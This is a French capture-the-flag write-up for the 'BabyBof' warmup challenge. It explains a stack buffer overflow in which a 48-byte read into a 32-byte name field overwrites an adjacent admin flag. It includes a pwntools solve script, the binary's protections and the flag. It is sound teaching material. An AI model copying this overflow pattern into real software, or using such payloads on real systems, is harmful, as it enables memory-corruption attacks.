# BabyBof — Warmup (pwn)

- **ID :** 77
- **Catégorie :** warmup
- **Type :** dynamic
- **Service :** `nc warmup-baby-bof.challenges.bsides.shellmates.club 12002`
- **Fichiers fournis :** `dist.zip` (`main.c`, `Dockerfile`, binaire `chall`)
- **Flag :** `shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}`

## 1. Contexte et énoncé

> Only admins get the flag. Tell me your name.

Le service nous demande notre nom, puis affiche « Admins only. » sauf si nous
sommes admin. Le dossier contient tout le code source : c'est un challenge
d'introduction au débordement de tampon sur la pile (*stack buffer overflow*).

## 2. Analyse du code

Le programme vulnérable tient en quelques lignes :

```c
struct user {
    char name[32];
    int admin;
};

static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

int main(void) {
    struct user u = {0};

    printf("Name: ");
    read(0, u.name, 48);

    if (u.admin)
        win();
    puts("Admins only.");
    return 0;
}
```

Deux points sautent aux yeux :

1. **La structure `u`** est composée de `name` (32 octets) suivi immédiatement
   de `admin` (un `int`, 4 octets). L'offset de `admin` est donc `0x20` (32).
2. **La lecture** `read(0, u.name, 48)` autorise 48 octets alors que `name`
   n'en fait que 32. On peut donc écrire 16 octets au-delà de `name`, et
   notamment écraser `u.admin`.

Le programme initialise `u` à zéro (`struct user u = {0}`), donc par défaut
`u.admin == 0`. Il suffit de rendre `u.admin` différent de zéro : n'importe
quelle valeur non nulle fonctionne, pas seulement 1.

Vérifions les protections du binaire :

```text
$ file chall
chall: ELF 64-bit LSB pie executable, x86-64, ..., not stripped

$ checksec --file=chall      # via pwntools : ELF('./chall').checksec()
RELRO: Full RELRO
Stack: No canary found
NX: Enabled
PIE: Enabled
```

Peu importe le PIE ici : on ne détourne pas l'exécution vers une adresse
arbitraire. On modifie simplement une variable voisine sur la pile, et le
programme appelle lui-même `win()`.

![Ghidra — décompilation de main() pour BabyBof](img/bsides/ghidra-babybof.png)

*Capture Ghidra : `main()` appelle `win()` si le champ `admin` de la structure est non nul.*

## 3. Exploitation

On envoie :

- 32 octets quelconques pour remplir `name` ;
- 4 octets pour `admin`, par exemple `p32(1)` (`\x01\x00\x00\x00`).

Le script complet est dans `challenges/warmup/babybof/solve.py` :

```python
from pwn import *

p = remote("warmup-baby-bof.challenges.bsides.shellmates.club", 12002)
p.recvuntil(b"Name: ")
p.send(b"A" * 32 + p32(1))
print(p.recvall(timeout=5).decode(errors="replace"))
```

Résultat contre le service distant :

```text
shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
```

## 4. Pourquoi ça marche

La pile contient le champ `u.name` suivi du champ `u.admin`. `read` ne s'arrête
pas au bout de 32 octets : il écrit les 48 octets demandés à partir de
l'adresse de `u.name`. Les octets 32 à 35 arrivent donc exactement sur
`u.admin`. Quand le programme teste `if (u.admin)`, la valeur vaut 1 et
`win()` lit puis affiche `flag.txt`.

## 5. Pièges de débutant

- **Croire que `read(0, u.name, 48)` est sûr parce que la taille est bornée.**
  La borne (48) est supérieure à la taille du champ (32) : c'est justement le
  bug.
- **Penser qu'il faut écrire `"admin"` dans `name`.** Le test ne porte pas sur
  le nom mais sur l'entier `admin` placé après.
- **Envoyer un `p64(1)` au lieu de `p32(1)`.** `admin` est un `int` de 4 octets ;
  écrire 8 octets continue d'écraser la pile au-delà du champ. Ça peut
  fonctionner par chance, mais `p32(1)` est la taille exacte.
- **Oublier `recvuntil(b"Name: ")`** : envoyer le payload trop tôt peut le
  faire consommer par autre chose ou le perdre. En pratique, attendre le prompt
  rend l'exploit fiable.

## 6. Fichiers produits

- `challenges/warmup/babybof/solve.py` — exploit testé contre le service distant
- `challenges/warmup/babybof/chall` — binaire extrait de `dist.zip`
